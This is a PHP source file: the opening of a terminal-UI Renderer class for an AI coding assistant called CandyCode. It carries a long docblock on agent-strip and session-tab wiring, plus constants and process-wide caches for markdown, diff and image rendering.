<?php

declare(strict_types=1);

namespace SugarCraft\Code;

use SugarCraft\Core\MouseMode;
use SugarCraft\Core\SgrState;
use SugarCraft\Core\Util\Parser;
use SugarCraft\Core\Util\Sanitize;
use SugarCraft\Core\Util\Token;
use SugarCraft\Core\Syntax\RegexHighlighter;
use SugarCraft\Core\Syntax\TokenKind;
use SugarCraft\Diff\Line as DiffLine;
use SugarCraft\Diff\LineKind;
use SugarCraft\Diff\Writer\SideBySideFormat;
use SugarCraft\Code\Config\StatusLineCommand;
use SugarCraft\Code\Context\HistoryMemo;
use SugarCraft\Code\Media\PreviewPaint;
use SugarCraft\Code\Media\PreviewSlots;
use SugarCraft\Code\Media\Voice\TranscribeCmd;
use SugarCraft\Code\Media\Voice\VoiceSession;
use SugarCraft\Code\Support\Clusters;
use SugarCraft\Code\Support\StartupSummary;
use SugarCraft\Code\Tui\ScreenReaderMode;
use SugarCraft\Code\Tui\ToolRowTarget;
use SugarCraft\Code\Tui\Transcript\ActivityRun;
use SugarCraft\Code\Tui\Transcript\ActivityRuns;
use SugarCraft\Code\Tui\Transcript\FittedBlock;
use SugarCraft\Code\Tui\Transcript\FittedBlockMemo;
use SugarCraft\Code\Tui\Transcript\StepNarration;
use SugarCraft\Code\Tui\Transcript\TranscriptBlockCache;
use SugarCraft\Code\Tui\Transcript\TranscriptBlockRecord;
use SugarCraft\Code\Tui\Transcript\TranscriptLayout;
use SugarCraft\Code\Tui\Transcript\ZoneLabelSearch;
use SugarCraft\Core\Util\Width;
use SugarCraft\Core\View;
use SugarCraft\Image\ImageLayer;
use SugarCraft\Image\ImageSource;
use SugarCraft\Image\Mosaic;
use SugarCraft\Mouse\Mark;
use SugarCraft\Mouse\Scanner;
use SugarCraft\Mouse\Sentinel;
use SugarCraft\Fuzzy\Highlighter;
use SugarCraft\Fuzzy\MatchResult;
use SugarCraft\Markdown\Render\SectionStream;
use SugarCraft\Markdown\Renderer as Markdown;
use SugarCraft\Style\Border;
use SugarCraft\Style\Style;
use SugarCraft\Widgets\Help\Help as KeyHelpWidget;
use SugarCraft\Widgets\Help\Styles as KeyHelpStyles;
use SugarCraft\Widgets\Key\Binding as KeyHelpBinding;
use SugarCraft\Widgets\Key\Help as KeyHelpRow;
use SugarCraft\Overlay\Position;
use SugarCraft\Overlay\Veil;
use SugarCraft\Code\Agents\AgentManager;
use SugarCraft\Code\Agents\Live\AgentLiveRegistry;
use SugarCraft\Code\Commands\KeyBinding;
use SugarCraft\Code\Commands\KeyBindingRegistry;
use SugarCraft\Code\Permissions\PermissionPromptStage;
use SugarCraft\Code\Permissions\ShellSubjectTools;
use SugarCraft\Code\Skills\SkillMentions;
use SugarCraft\Code\Tui\AgentStatusBar;
use SugarCraft\Code\Tui\AgentViewPane;
use SugarCraft\Code\Tui\DiffGutter;
use SugarCraft\Code\Tui\Pane;
use SugarCraft\Code\Tui\SessionPicker;
use SugarCraft\Code\Tui\SessionTabStrip;
use SugarCraft\Code\Tui\Components\AgentDashboardPane;
use SugarCraft\Code\Util\TokenCount;
use SugarCraft\Code\Tui\Components\PaneLabel;
use SugarCraft\Code\App\ToolResultsMsg;

/**
 * Pure view function for {@see Chat} — the renderer that actually paints
 * the transcript a real user running `bin/candy-code` sees.
 *
 * It is reached two ways, and both are live: `Chat::view()` calls
 * {@see self::render()} for a Chat driven standalone, and the pane shell
 * `bin/candy-code` runs today ({@see \SugarCraft\Code\Cli\Bootstrap::app()}
 * -> {@see \SugarCraft\Code\App\App::view()} ->
 * {@see \SugarCraft\Code\Tui\Renderer::renderView()}) delegates its chat
 * pane's BODY back to this class against the hosted `Chat`. So
 * `src/Tui/Renderer.php` is the surrounding chrome/compositor rather than a
 * rival transcript renderer — the "second, parallel renderer nothing ever
 * constructs" this docblock used to describe was merged onto, not deleted.
 * This class still holds no reference to it (see the "R20 wiring decision"
 * note below); the dependency runs one way only.
 *
 * Lays out the conversation scrollback (with each turn rendered through
 * SugarMarkdown) above a fixed input area at the bottom, plus — when the
 * matching {@see Chat} state is present — a session tab strip and an agent
 * status/view section.
 *
 * Rendered shape:
 *
 *   session-a | [session-b] | session-c        ← only when ≥2 sessions exist
 *   ┌─ CandyCode ───────────────────────┐
 *   │ user> hello                        │
 *   │ assistant: ## Hi there!             │
 *   │            paragraph of markdown    │
 *   │ user> question                     │
 *   │ assistant: …                        │
 *   ├─────────────────────────────────────┤
 *   │ > █                                 │   ← input area
 *   └─────────────────────────────────────┘
 *   Enter to send · Esc / ^C to quit
 *   ● reviewer [working] Reviews code…  0s  0 tok | $0.0000   ← only when
 *   ┌─ agents ────────────────────────────┐                     Chat has an
 *   │ ● reviewer [working]  Reviews code… │                     AgentManager
 *   └──────────────────────────────────────┘                    with active agents
 *
 * The SugarMarkdown renderer is constructed once per call (cheap;
 * just holds a theme reference). Only the assistant's Markdown gets
 * rendered through SugarMarkdown; the raw user/system turns and the
 * in-progress input are run through {@see Sanitize::untrustedForDisplay()}
 * (escape/control strip plus CR → LF) first (see the render methods and
 * {@see untrusted()} for why).
 *
 * ## R20 wiring decision (agent status/view + session tabs)
 *
 * {@see \SugarCraft\Code\Tui\AgentStatusBar} and
 * {@see \SugarCraft\Code\Tui\AgentViewPane} already accept plain
 * `list<AgentDisplayState>` + primitives as their render() arguments, NOT
 * an `App` — so option (a) from the R20 brief ("adapt the components to
 * accept the specific Chat-derived data they actually need") was already
 * true for them with zero changes to those two classes. That made it the
 * smaller move versus option (b) (building a throwaway `App::new(...)`
 * adapter here): `App::new()` requires a real `ProviderInterface`, which
 * `Chat` does not hold (it holds the unrelated `Backend` interface), so
 * satisfying that constructor here would mean fabricating a fake provider
 * purely to appease a type signature we don't otherwise need. This class
 * takes its rows straight from the Chat's manager instead, through
 * {@see \SugarCraft\Code\Tui\Components\AgentDashboardPane::managerEntries()}
 * — one row per run, the same rows the Agents pane lists.
 *
 * ### R20.fix, CLOSED: `agentManager` IS populated in production
 *
 * The rendering below is only reachable when `Chat::agentManager()` is
 * non-null, and until Phase 1 item 1 it never was:
 * `SugarCraft\Code\Cli\Bootstrap::chat()` — the construction path
 * `bin/candy-code` actually runs — passed no `agentManager:` argument, so
 * `renderAgentView()` returned `''` for every real user regardless of
 * config, and the path was exercised only by tests constructing
 * `new Chat(agentManager: ...)` directly. That item added
 * `Bootstrap::agentManager()` (built from `Bootstrap::provider()` +
 * `Bootstrap::skillRegistry()`, the two collaborators this note used to
 * record as unavailable) and passes it in, so the strip below is now
 * REACHABLE — which is not the same as populated.
 *
 * ⚠️ THE REST OF THIS PARAGRAPH USED TO SAY `WorkflowEngine` IS NEVER
 * CONSTRUCTED AND THAT `Chat::executeAgents()` IS THE ONE PRODUCTION ROUTE
 * INTO `AgentManager::executeAll()`. BOTH WERE TRUE WHEN WRITTEN AND BOTH ARE
 * NOW FALSE. Phase 2 item 3 landed
 * `Bootstrap::workflowEngine()` and `Bootstrap::agentManager()`, wired side by
 * side into `Bootstrap::chat()`'s `new Chat(` as the `workflowEngine:` and
 * `agentManager:` arguments; `Chat::__construct()` links the two; and
 * `WorkflowEngine::executeParallelStage()` calls `AgentManager::executeAll()`,
 * which files every `SubAgent` under the manager's SUB-AGENT map and streams
 * onto its `output`.
 *
 * ⚠️ AND THAT STILL DOES NOT POPULATE THIS STRIP — a first correction of this
 * paragraph claimed it did, and the claim was measured false.
 * `renderAgentView()` below reads `AgentManager::active()`, which iterates the
 * REGISTERED map (`AgentManager::$agents`, written only by `register()`).
 * `executeParallelStage()` never registers: it builds ad-hoc `Agent`s named
 * `$task->name ?? $task->agentType` in `executeParallelStage()` and passes the
 * `SubAgent`s straight to `executeAll()`. Neither shipped workflow names a
 * parallel task after a roster agent — `examples/workflows/lint-then-fix.yaml`
 * names `style-fixer`/`correctness-fixer`, `workflows/deep-research.php` names
 * `docs-explorer`/`code-analyzer`/`pitfalls-researcher`/`integration-researcher`,
 * and `Bootstrap::agentRoster()` ships coder/reviewer/debugger/architect/
 * tester/devops — so `active()` cannot see one, and a `/workflow run` leaves
 * this strip exactly as blank as it was.
 *
 * The shell's split-pane compositor solved its half of this by reading
 * `liveOutputs()`, which now derives from the sub-agent map instead; THIS
 * strip has not been changed to match, and doing so is its own decision
 * (`active()` is a registration accessor that four other call sites share).
 *
 * The second half of the reason this strip stayed blank — that no frame
 * painted during a run at all — is GONE. `Chat::workflowRun()` no longer calls
 * `WorkflowEngine::run()` synchronously from inside `update()`: it hands the
 * run to a `\Fiber` that a periodic timer on the ReactPHP loop steps, and
 * `AgentWorkerPool::pumpProgress()` mirrors each running sub-agent's partial
 * output onto it, so the compositor paints while the workflow is still going.
 * See `Chat::workflowRun()` and `Chat::driveWorkflowFiber()`.
 *
 * ⚠️ Three docblocks (this one, `Tui\Renderer::agentSplitWidth()`, and
 * `Chat::workflowRun()` itself) used to record that gap as "KNOWN GAP issue
 * #79", citing `Chat.php:6212` dispatched at `:5480`. Every part of that was
 * stale: the call sites had drifted to `:6478`/`:6390`, and detain/sugarcraft
 * #79 is a MERGED pull request titled "Phase 9+: CandyMetrics — telemetry // @rename-keep historical PR-title citation
 * primitives + SugarSshServer middleware" that has nothing to do with any of this.
 * No open issue ever tracked it. Cited here so the next reader does not go
 * looking for #79 again.
 *
 * The OTHER route opened with E675: `Tools\BuiltIn\TaskTool`
 * (P8.13) is the model-turn delegation path —
 * `Bootstrap::chat()` binds the session's one `AgentManager` into the tool
 * feed, and a `Task` call builds a roster agent's run with
 * `AgentManager::createSubAgent()` and drives it — on the calling engine
 * when the tool is bound to one, through `AgentManager::executeAll()` and
 * the worker pool when it is not. Delegation from a model turn is live.
 *
 * What that does NOT mean is a permanent agent strip on every launch:
 * `Bootstrap::agentRoster()` registers its agents INACTIVE, and
 * `AgentManager::active()` promotes one only while it has a live sub-agent.
 * A session where nothing has been delegated still renders `''` here — the
 * same blank frame as before, now for the right reason; with the Task feed
 * live, a blank frame means "nothing delegated yet", no longer "delegation
 * is impossible". `handleAgentsCommand()`
 * keeps its "not configured" degradation for embedders that construct a
 * `Chat` without a manager.
 *
 * `elapsedSeconds`/`tokensUsed`/`costUsd` have been real per-agent telemetry
 * since W3.S5b (see {@see \SugarCraft\Code\Tui\Components\AgentDashboardPane::managerEntries()}), and Phase 1 item 1 added the
 * missing fourth: `AgentManager::liveOutput()`/`liveOutputs()`, the public
 * "current live output buffer" accessor this note used to say had to exist
 * before {@see \SugarCraft\Code\Tui\AgentOutputPane} or the P5.S7/S8
 * split-pane renderer (`self::renderWithSplit()`/`renderForCurrentEnvironment()`
 * on `Tui\Renderer`, meant for laying out *multiple* agents' live output side
 * by side) could be wired to anything but empty tiles.
 * {@see \SugarCraft\Code\Tui\Components\AgentDashboardPane} consumes it
 * already, and Phase 8 item 4 has since answered the layout
 * question the rest of this paragraph was waiting on: the compositor is WIRED,
 * and it does NOT replace this strip.
 *
 * {@see \SugarCraft\Code\Tui\Renderer::renderView()} splits its content band
 * whenever `liveOutputs()` is non-empty and the terminal is at least 80
 * columns, putting a {@see \SugarCraft\Code\Tui\Components\AgentSplitColumn}
 * of per-agent tiles to the RIGHT of the shell band — so the split is a
 * property of the SHELL frame, one nesting level above this class. What
 * `render()` draws here is the in-transcript single-column strip, unchanged.
 * The two are not redundant: this one is a line in the transcript, the
 * compositor's is a column beside it, and a session that has no `App` shell
 * around it — or a terminal under 80 columns — still gets this one and only
 * this one. Their VISIBILITY during a workflow now differs, and this is the
 * line that used to get it wrong — it still said "neither is visible … for
 * the issue-#79 reason above" fifty lines BELOW the paragraph that records
 * that reason as gone. The compositor's column DOES paint during a run
 * (fiber-driven frames plus `pumpProgress()`, per that paragraph); this
 * in-transcript strip still does not, for the entirely separate reason at the
 * top of this block — it reads `active()`, the REGISTERED map, and a
 * workflow's parallel agents are never registered. The compositor's docblock
 * ({@see \SugarCraft\Code\Tui\Renderer::agentSplitWidth()}) carries the
 * measurement.
 * `src/Tui/Components/AgentsPane.php` — also in R20's file list
 * — is untouched by THIS class for a different reason than the one recorded
 * here originally. The `App`-keyed pane system it belongs to is no longer
 * disconnected (see the opening paragraph), but that does NOT mean the shell
 * paints `AgentsPane`: {@see \SugarCraft\Code\Tui\Renderer::renderView()}
 * diverts a FOCUSED `Pane::Agents` to the full-width
 * {@see \SugarCraft\Code\Tui\Components\AgentDashboardPane} before any
 * sidebar is built, so on a focused-Agents frame the dashboard is still the
 * only agents surface in play. Docking phase 2 took the seam off death row,
 * though: the sidebar composition ({@see \SugarCraft\Code\Tui\Renderer::renderSide()})
 * paints `AgentsPane` for an Agents slot in the dock while any other pane
 * holds focus — the side-by-side re-entry the seam was preserved for.
 * `Tui\Renderer::rightSidebar()`'s own docblock
 * records the same thing from the other side; the two are meant to agree.
 *
 * Do not "confirm" the opposite by eye: `AgentDashboardPane` delegates to
 * {@see \SugarCraft\Code\Tui\AgentViewPane}, which draws an identically
 * worded `' agents '` border title and `(no active agents)` empty state. On
 * a 120-column terminal the box actually in the frame is 120 wide and the
 * 34-column `AgentsPane` block appears nowhere in it — width, not wording,
 * is what tells the two apart.
 *
 * `Tui\SessionTabs` IS instantiated here — since the ISS-102 owner ruling it
 * is the strip's source: `Chat` carries one per run (seeded with the launch
 * session's tab; every route that puts a session in front of the user opens
 * or focuses its tab), and this method renders `Chat::openTabs()` in tab
 * order. The R20-era note explaining why the class was skipped — its
 * constructor seeding a synthetic "main" tab made it a shape for a fresh
 * boot rather than for hydrating N store rows — described the store-listing
 * strip this replaced; the synthetic tab still stands alone for a Chat with
 * no session, where the strip's `< 2` threshold renders nothing.
 *
 * ### Session rows are created lazily (ISS-102)
 *
 * `renderSessionTabStrip()` reads {@see Chat::openTabs()}; the rows behind
 * those tabs are real `SessionStore` rows. A plain launch no longer writes
 * one up front: `Cli\Bootstrap::openSession()` returns a minter closure and
 * `Chat::dispatchTurn()` runs it the first time a prompt goes out, so an
 * abandoned launch leaves no empty session record. `--continue`'s fallback
 * (`Cli\Bootstrap::seedSession()`) still resumes the most recent row or
 * creates one eagerly, the palette's "New session" and `/branch` create
 * theirs when the user asks, and the server mints rows on session creation.
 *
 * The strip appears the moment a SECOND tab is open — the same threshold
 * App's deck route switches at — so with two or more tabs the
 * current one is always bracketed and highlighted, satisfying the issue's
 * third bullet; the store listing remains the picker's catalog.
 */
final class Renderer
{
    /** Maximum rows AgentViewPane renders before clipping (see AgentViewPane::render()). */
    private const AGENT_VIEW_MAX_ROWS = 10;

    /**
     * Maximum diff rows {@see renderDiff()} paints before it clips and prints
     * an "N more lines" trailer. A single Edit can rewrite hundreds of lines;
     * without a cap the diff alone would fill the viewport and evict the whole
     * transcript once {@see render()}'s tail-clipping runs.
     *
     * The DEFAULT of the `diffPreviewRows` setting (roadmap N-P4g);
     * {@see renderDiff()} reads {@see diffPreviewRows()}.
     */
    public const DIFF_MAX_ROWS = 24;

    /** The diff rows painted before the trailer: `diffPreviewRows` (N-P4g). */
    private static function diffPreviewRows(): int
    {
        return \SugarCraft\Code\Config\Settings\UiSettings::int('diffPreviewRows');
    }

    /**
     * Columns of diff text {@see renderDiff()} insists on keeping before it
     * will spend any on {@see DiffGutter}'s line numbers. Below this the gutter
     * would be eating a third of a narrow viewport to annotate rows that have
     * been truncated back to their `+`/`-` marker.
     */
    private const DIFF_MIN_BODY_COLS = 24;

    /**
     * Viewport columns at which `diffStyle: auto` switches from the unified
     * paint to side-by-side (C-TUI-2.c). Below this each half would be
     * narrower than a normal source line and every changed row would arrive
     * as two truncated columns; at or above it each half keeps roughly 55
     * cells past its number gutter, enough to read old against new.
     *
     * PUBLIC because {@see \SugarCraft\Code\Tui\DiffGutter}'s split gutters
     * and the split render test both need the same threshold rather than a
     * second literal.
     */
    public const DIFF_SPLIT_MIN_COLS = 120;

    /**
     * Cells of body (marker column included) each half of a split hunk must
     * keep to be painted side-by-side at all. Below it the hunk falls back to
     * full-width unified rows — a wide line-number gutter can eat both halves
     * even in a viewport past {@see DIFF_SPLIT_MIN_COLS}.
     */
    private const DIFF_SPLIT_MIN_SIDE_COLS = 8;

    /**
     * Which diff layout to paint: the `diffStyle` setting (C-TUI-2.c), one of
     * `auto`, `unified`, `split`. The setting validates as an Enum, so a bad
     * spelling already resolved to the default before it got here; the match
     * is defence against a future unvalidated reader, not a second validator.
     */
    private static function diffStyle(): string
    {
        $style = (string) \SugarCraft\Code\Config\Settings\UiSettings::value('diffStyle');

        return match ($style) {
            'split' => 'split',
            'unified' => 'unified',
            default => 'auto',
        };
    }

    /**
     * Columns the transcript shell's own chrome consumes, subtracted before
     * anything inside it is truncated to width.
     *
     * ZERO since CL-3: the shell's rounded border + `padding(1, 2)` (6 cols,
     * 4 rows) was removed because the hosted App paints its own ChatPane box
     * around this frame — the double chat frame. The transcript now paints
     * bare. The const is KEPT (at 0) rather than deleted because every
     * consumer below reads its derivation through it — content width, the
     * picker overlays, the slash menu, the permission modal, the selection
     * inset — and `Commands\TranscriptTable::CHROME_COLS` is reflection-pinned
     * equal to it; if a frame ever comes back, the number returns HERE.
     *
     * PUBLIC since E744 WS4: {@see \SugarCraft\Code\Tui\SessionPicker::overlayGeometry()}
     * and {@see Chat}'s picker-zone whitelist must size the overlay with the
     * same number {@see renderSessionPicker()} paints it with, and a second
     * literal would be a drift waiting to happen.
     */
    public const SHELL_CHROME_COLS = 0;

    /**
     * Columns the "/" popup's own frame costs on top of
     * {@see SHELL_CHROME_COLS}: `border()` is 1 each side and `padding(0, 1)`
     * is another 1 each side. Named because the row budget in
     * {@see renderSlashMenu()} has to subtract it and a boundary spelled twice
     * is a boundary that drifts.
     */
    private const SLASH_MENU_CHROME_COLS = 4;

    /**
     * Rows the "/" popup's own frame costs: `border()` is 1 above and 1 below
     * ({@see SLASH_MENU_CHROME_COLS}'s vertical twin — `padding(0, 1)` adds
     * none). The height budget in {@see renderView()} subtracts it so the
     * box, not the transcript, eats the popup's border rows.
     */
    private const SLASH_MENU_CHROME_ROWS = 2;

    /**
     * Terminal widths below which {@see renderSlashMenu()}'s narrowest painted
     * row cannot fit: its own chrome ({@see SLASH_MENU_CHROME_COLS}), the two
     * columns every row spends on its "▸ "/"  " marker, and one content cell.
     * Owned by the frame's clip decision in {@see renderView()} — see the
     * comment there for why this, not the removed shell's chrome, is what the
     * clip triggers on.
     */
    private const SLASH_MENU_MIN_COLS = 7;

    /**
     * Chrome {@see renderInput()}'s box spends on itself: `border()` is 1 cell
     * each side and `padding(0, 1)` is another 1 each side.
     *
     * NOT {@see SHELL_CHROME_COLS} — which CL-3 zeroed when the transcript
     * shell's border went (it had been the same arithmetic for the shell's
     * wider `padding(1, 2)`). The input box kept its frame. Named because the
     * draft's wrap budget subtracts it and a boundary spelled twice is a
     * boundary that drifts.
     */
    private const INPUT_CHROME_COLS = 4;

    /**
     * Cells the `"> "` prompt (and the matching continuation indent) takes out
     * of {@see renderInput()}'s per-row text budget.
     */
    private const INPUT_PROMPT_COLS = 2;

    /**
     * Fixed head of a finished tool row, ahead of the model-chosen tool name.
     * Named because {@see renderToolResults()} subtracts its width from the row
     * budget and a boundary spelled twice is a boundary that drifts. The word
     * is translated, so the head is built per call and measured by width.
     */
    public static function toolRowPrefix(): string
    {
        return '🔧 ' . Lang::t('tui.tool.row_label') . ' ';
    }

    /**
     * The head prefix of a Skill tool row — `✨ skill: <name>` instead of the
     * generic `🔧 tool: Skill`, so the collapsed transcript says WHICH skill
     * loaded (lane B, skills-qa F1). Pairs with {@see toolRowPrefix()}: same
     * shape, same verbatim-prefix law for the click zones.
     */
    public static function skillRowPrefix(): string
    {
        return '✨ ' . Lang::t('tui.skills.row_label') . ' ';
    }

    /** Below this many columns an argument hint is dropped, not truncated. */
    private const SLASH_MENU_MIN_HINT_COLS = 4;

    /**
     * Below this many columns the description stops giving columns up and the
     * hint is cut instead - the README's fitting order (ISS-098) keeps some
     * prose on every row: "the name (the row's identity)" is protected last,
     * and a row that says only `/cmd <arg>` does not say what `/cmd` is for.
     */
    private const SLASH_MENU_DESC_MIN_COLS = 12;

    /**
     * How many times {@see wrapToPane()} may re-ask {@see Width::wrapAnsi()} for
     * a narrower wrap before it gives up and cuts.
     *
     * Only ever reached by a row whose grapheme clusters the wrap and the
     * measure disagree about (see {@see wrapToPane()}); the observed cases —
     * regional-indicator flags and skin-tone modifiers, a constant factor of two
     * — converge in four. 8 is that with room, and it is a cap on WORK rather
     * than on correctness: the cut backstop holds the bound either way.
     */
    private const WRAP_RETRY_MAX = 8;

    /**
     * Narrowest tail {@see toolCallSuffix()} will draw. Below this the row is
     * left as-is: four columns of an elided command tells the user nothing
     * and only costs the status marker its breathing room.
     */
    private const TOOL_DESCRIPTION_MIN_COLS = 8;

    /**
     * Cell width a tool-result image ({@see renderToolImage()}) is scaled to
     * before its height is derived from the source aspect ratio. Literally
     * §9 E3's `$w = 40`: wide enough for a screenshot to be
     * legible, narrow enough that it still fits inside the chat shell on an
     * 80-column terminal without pushing the transcript off-screen.
     */
    private const IMAGE_COLS = 40;

    /**
     * Distinct encoded pictures {@see $imageCache} keeps before it starts
     * evicting the least recently used one. A handful is enough to cover every
     * image still on screen (the transcript is tail-clipped to one viewport)
     * while keeping the retained blob bytes bounded in a session that scrolls
     * hundreds of screenshots past.
     */
    private const IMAGE_CACHE_MAX = 8;

    /**
     * Encoded pictures, keyed by source bytes + cell box + protocol, in
     * least-recently-used-first order.
     *
     * SHARED-PROCESS CONTRACT (sp-m4): every static cache in this region —
     * this one, the markdown memo, the stream/style/plain-row memos and the
     * hidden-body memo — is process-global, not instance state the caller
     * can clone away. Keys are content-addressed, so a forked turn child
     * inherits a warm cache by copy-on-write, may add to its own copy, and
     * can never poison the parent's (writes die with the child); the
     * renderer is single-threaded per process, so no lock is owed. The one
     * rule a future entry must keep: NEVER key anything on ambient mutable
     * state (terminal size, theme identity) without folding that state into
     * the key or invalidating on its change — the caches' correctness is the
     * pure-function-of-key property this sentence defends.
     *
     * `Program::renderFrame()` calls `Chat::view()` on EVERY dirty frame - each
     * keystroke, each streaming chunk, each spinner tick - so without this an
     * image-bearing tool result would re-decode its bytes through ext-gd and
     * re-encode the picture on every one of those frames, for every image still
     * in the transcript. That is single-digit milliseconds for half-block but
     * hundreds of milliseconds for Sixel, i.e. exactly the pixel-graphics
     * protocols this feature exists to enable would be the ones that make the
     * TUI unusable. The output is a pure function of the key, so memoizing it
     * is safe.
     *
     * @var array<string, array{ok: bool, body: string}>
     */
    private static array $imageCache = [];

    /**
     * Distinct header probes {@see $imageProbeMemo} keeps before it starts
     * evicting the least recently used one. The same ceiling as the encoded
     * pictures above: a probe is only useful while its picture is on screen.
     */
    private const IMAGE_PROBE_MAX = 8;

    /**
     * Source pixel dimensions keyed by the digest of the source bytes, in
     * least-recently-used-first order (B-41, m52(A-id)).
     *
     * The picture cache above cannot carry the dimensions: they feed its key,
     * so they must be known before it is consulted. This memo answers that
     * chicken-and-egg with a parse of its own - one per distinct picture
     * instead of one per frame, per picture. The key is a content digest and
     * nothing else, so the SHARED-PROCESS CONTRACT stated on {@see $imageCache}
     * needs no ambient folding here.
     *
     * A null value is a NEGATIVE memo: the header was unreadable, and a
     * corrupt screenshot should cost one probe rather than a parse per
     * repaint. Callers omit the dimensions leg on null - never a lie.
     *
     * @var array<string, array{0: int, 1: int}|null>
     */
    private static array $imageProbeMemo = [];

    /**
     * Distinct settled assistant bodies {@see $markdownMemo} keeps before it
     * evicts the least recently used one.
     *
     * Unlike {@see IMAGE_CACHE_MAX}, this bound has to be larger than the
     * number of assistant turns in a long session. The whole transcript is
     * rendered on every frame, oldest turn first, so an LRU smaller than the
     * transcript evicts each entry just before it is needed again and never
     * hits. An entry is the rendered SGR text of one reply, a few KB, so
     * 4096 of them is tens of MB at worst. A session with more turns than
     * that is only as slow as it was before the memo.
     */
    private const MARKDOWN_MEMO_MAX = 4096;

    /**
     * Rendered SugarMarkdown bodies of settled assistant turns, keyed by wrap
     * width and a hash of the source text, least recently used first
     * (audit 15b-10).
     *
     * `Program::renderFrame()` repaints on every keystroke, token batch and
     * tick, and {@see renderHistory()} used to re-parse every assistant reply
     * on every one of those frames: 0.7 s per keystroke at 200 exchanges. A
     * settled reply does not change, and its body is a pure function of
     * (source, width, markdown theme): SugarMarkdown reads no clock, environment
     * or terminal state while rendering, and one renderer instance renders a
     * given source to the same bytes however many documents it rendered
     * before. Everything with per-frame side effects (the thought row's
     * click zone, tool rows, image markers) stays outside the memo.
     *
     * The theme is not in the key. The memo belongs to one markdown theme
     * object, {@see $markdownMemoTheme}, and is emptied when a frame renders
     * with a different one. A theme switch costs one cold frame. Keying on
     * spl_object_id() instead would be unsafe, because PHP reuses the id of
     * a freed object.
     *
     * @var array<string, string>
     */
    private static array $markdownMemo = [];

    /** @var \WeakReference<\SugarCraft\Markdown\Theme>|null the theme {@see $markdownMemo} was filled with */
    private static ?\WeakReference $markdownMemoTheme = null;

    /**
     * Bound for the settled diff render memo. Entries are whole rendered diff
     * blocks rather than transcript lines — one expanded tool row can be tens
     * of KB — and settled diffs do not recur across a session the way turns
     * do, so this bound keeps the worst case modest instead of transcript-sized.
     */
    private const DIFF_MEMO_MAX = 256;

    /**
     * Rendered settled tool-row diff blocks, keyed by the diff bytes plus every
     * ambient state the render reads, least recently used first (M-12).
     *
     * {@see renderDiff()} is a pure function of (diff, width, theme) and the
     * ambient reads named in the key below, but it re-walked the entire diff on
     * every painted frame while a tool row was expanded — gutter parse, file
     * headers, per-row language classification, per-row sanitise/truncate/
     * highlight, and the box render — a flat per-frame cost measured against
     * the diff size (rollup M-12). A settled diff does not change, so repeats
     * are served from here, exactly as settled markdown is.
     *
     * The ambient state is folded into the key, never trusted: the row cap and
     * the unified/split style come from UiSettings, screen-reader mode changes
     * the box border, and the overflow trailer is locale-dependent through
     * `Lang::t`. The theme is NOT in the key: the memo belongs to one
     * {@see Theme} object, {@see $diffMemoTheme}, and is emptied when a frame
     * renders with a different one. A theme switch costs one cold frame.
     *
     * @var array<string, string>
     */
    private static array $diffMemo = [];

    /** @var \WeakReference<Theme>|null the theme {@see $diffMemo} was filled with */
    private static ?\WeakReference $diffMemoTheme = null;

    /** Ceiling for {@see $toolBodyMemo} — settled bodies are few per session. */
    private const TOOL_BODY_MEMO_MAX = 256;

    /**
     * Content-addressed memo for the settled tool rows' body leg — the block
     * {@see settledToolBody()} renders for an expanded row, or for a
     * collapsed row whose body is kept (an error's reason, a picture
     * caption). Mirror of {@see $diffMemo} for the input the M-12 memo does
     * not cover: the row body was scrubbed AND re-collapsed on every frame
     * while the transcript painted (cc-review-1111 M-9), the third seat of
     * the per-frame full-input cluster after the hidden-body count and the
     * diff.
     *
     * Same shared-process contract as {@see $imageCache}: keyed on the raw
     * body's hash plus every ambient read that changes the painted bytes —
     * the collapse/expand state, the keep-when-collapsed state, the preview
     * line budget, the character budget, and the locale (the trailer and the
     * hidden-row wording run through `Lang::t`). The theme is NOT in the
     * key: the memo belongs to one {@see Theme} object,
     * {@see $toolBodyMemoTheme}, and is emptied when a frame renders with a
     * different one. A theme switch costs one cold frame.
     *
     * @var array<string, string>
     */
    private static array $toolBodyMemo = [];

    /** @var \WeakReference<Theme>|null the theme {@see $toolBodyMemo} was filled with */
    private static ?\WeakReference $toolBodyMemoTheme = null;

    /**
     * The streaming partial's incremental render state (audit 15b-10).
     *
     * A streaming reply only grows, and re-parsing all of it on every token
     * batch cost 2.1 s per frame at 200 KB. SugarMarkdown's
     * {@see SectionStream} splits Markdown at top-level boundaries the parser
     * confirms, where rendering the pieces separately gives the same bytes as
     * rendering the whole (the law {@see Markdown::stream()} is pinned to),
     * and carries link reference definitions across them. Here the stream is
     * kept alive between frames. Each frame feeds it only the bytes that
     * arrived since the last one; the sections it answers are final and are
     * appended to `bodies` once. What it has not answered yet (the open tail,
     * and any section waiting for a definition) is rendered again each frame
     * from a clone.
     *
     * Valid while `consumed` is a prefix of the new partial and the theme
     * and width are unchanged. Any other partial (a new turn, a retry, a
     * resize) starts a new state.
     *
     * The open tail's preview is kept with the state (`preview`): between
     * token batches the 30 fps repaint ticks reach this method with the
     * SAME partial (the spinner animates, the reply does not), and re-running
     * the whole-tail `finish()` on unchanged bytes is pure waste - measured
     * 34 ms per idle frame at a 32 KB open code fence, on top of a
     * quadratically growing preview. An unchanged partial replays from the
     * cache; a grown one recomputes it. (The growth frames themselves stay
     * whole-tail renders on purpose: SugarMarkdown pads every fenced line to the
     * block's widest line, so a later line REWRITES earlier rows' bytes and no
     * incremental splice can be byte-identical - the append-stability probes
     * behind cl-4 FIX-B. Making growth frames incremental is a SugarMarkdown
     * seam, not a Renderer one.)
     *
     * @var array{theme: \WeakReference<\SugarCraft\Markdown\Theme>, width: int, consumed: string, stream: SectionStream, bodies: string, preview: array{src: string, out: string}|null}|null
     */
    private static ?array $streamMemo = null;

    /**
     * Distinct styled rows {@see $styleTokenMemo} keeps. Large for the same
     * reason as {@see MARKDOWN_MEMO_MAX}: it has to hold every row of a long
     * transcript, or the oldest rows are evicted just before the next frame
     * reads them again.
     */
    private const STYLE_TOKEN_MEMO_MAX = 32768;

    /**
     * {@see styleTokens()}'s results, keyed by the row itself. Rows are already
     * cut to the pane width when they get here, so the keys are short.
     *
     * @var array<string, array{0: list<Token>, 1: bool, 2: SgrState, 3: string}>
     */
    private static array $styleTokenMemo = [];

    /** @var array{0: list<Token>, 1: bool, 2: SgrState, 3: string}|null {@see styleTokens()}'s answer for a row with no ESC */
    private static ?array $plainRow = null;

    private static ?SgrState $initialSgrState = null;

    /**
     * {@see hiddenBodyLineCount()}'s answers, keyed by body length and hash.
     * Bounded by {@see MARKDOWN_MEMO_MAX}, since there is at most one entry
     * per tool call in the transcript.
     *
     * @var array<string, int>
     */
    private static array $hiddenBodyMemo = [];

